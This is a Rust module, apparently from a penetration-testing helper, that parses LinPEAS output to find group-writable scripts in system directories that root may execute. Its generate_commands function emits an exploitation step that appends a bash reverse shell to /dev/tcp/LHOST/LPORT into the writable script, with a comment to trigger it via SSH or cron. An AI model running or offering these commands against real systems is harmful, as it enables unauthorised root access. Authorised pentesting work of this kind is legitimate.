//! Detect group-writable executable scripts in system directories from LinPEAS output.
//!
//! These scripts may be called by root via MOTD, cron, or service.

use regex::Regex;
use std::collections::{BTreeSet, HashSet};
use std::sync::OnceLock;

use crate::model::Finding;

fn timestamp_path_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^\d{4}-\d{2}-\d{2}[+T]\d{2}:\d{2}:\d{2}(?:\.\d+)?\s+(/\S+)").unwrap()
    })
}

fn ls_l_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^([-dl][rwxsStT-]{9})\s+\d+\s+\S+\s+\S+\s+\d+\s+\S.+\s+(/\S+)$").unwrap()
    })
}

fn bare_script_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"^(/[^\s,;'"]+(?:\.sh|\.py))$"#).unwrap())
}

const EXCLUDED_PREFIXES: [&str; 9] = [
    "/home/",
    "/root/",
    "/tmp/",
    "/var/tmp/",
    "/etc/update-motd.d/", // handled by motd_writable
    "/usr/bin/",
    "/usr/sbin/",
    "/bin/",
    "/sbin/",
];

const STRONG_SIGNAL_PREFIXES: [&str; 3] = ["/opt/", "/srv/", "/usr/local/"];

fn is_excluded(path: &str) -> bool {
    EXCLUDED_PREFIXES.iter().any(|p| path.starts_with(p))
}

fn is_writable_perm(perm: &str) -> bool {
    let b = perm.as_bytes();
    b.len() >= 10 && (b[5] == b'w' || b[8] == b'w')
}

fn is_strong_signal_dir(path: &str) -> bool {
    STRONG_SIGNAL_PREFIXES.iter().any(|p| path.starts_with(p))
}

/// Return (path, confidence) tuples for group-writable scripts in system directories.
pub fn parse_writable_exec_section(section_text: &str) -> Vec<(String, String)> {
    let mut writable_scripts: BTreeSet<String> = BTreeSet::new();
    let mut exec_user_paths: HashSet<String> = HashSet::new();

    for line in section_text.lines() {
        let stripped = line.trim();
        if stripped.is_empty() {
            continue;
        }

        // Timestamp lines come from "Executable files potentially added by user"
        if let Some(m) = timestamp_path_re().captures(stripped) {
            let path = &m[1];
            if !is_excluded(path) {
                exec_user_paths.insert(path.to_string());
            }
            continue;
        }

        // ls -l permission lines
        if let Some(m) = ls_l_re().captures(stripped) {
            let perm = &m[1];
            let path = &m[2];
            let name = path.rsplit('/').next().unwrap_or(path);
            if is_writable_perm(perm)
                && !is_excluded(path)
                && (name.ends_with(".sh") || name.ends_with(".py"))
            {
                writable_scripts.insert(path.to_string());
            }
            continue;
        }

        // Bare path lines (e.g. from "Group users:" listing)
        if let Some(m) = bare_script_re().captures(stripped) {
            let path = &m[1];
            if !is_excluded(path) {
                writable_scripts.insert(path.to_string());
            }
        }
    }

    writable_scripts
        .into_iter()
        .map(|path| {
            if exec_user_paths.contains(&path) || is_strong_signal_dir(&path) {
                (path, "HIGH".to_string())
            } else {
                (path, "MEDIUM".to_string())
            }
        })
        .collect()
}

pub fn generate_commands(script_path: &str) -> Vec<String> {
    vec![
        format!("cat /etc/update-motd.d/* 2>/dev/null | grep -F '{script_path}'"),
        format!("grep -r '{script_path}' /etc/cron* /etc/rc* /etc/init.d/ 2>/dev/null"),
        "# If called by root — append a reverse shell:".to_string(),
        format!("echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> {script_path}"),
        "# Then trigger by SSHing in or waiting for cron/service restart".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_writable_exec_section(section_text)
        .into_iter()
        .map(|(path, confidence)| Finding {
            script_path: Some(path.clone()),
            severity: confidence,
            ftype: "writable_exec_script".to_string(),
            description: Some(
                "Group-writable executable script in system directory — may be called by root"
                    .to_string(),
            ),
            commands: generate_commands(&path),
            ..Default::default()
        })
        .collect()
}
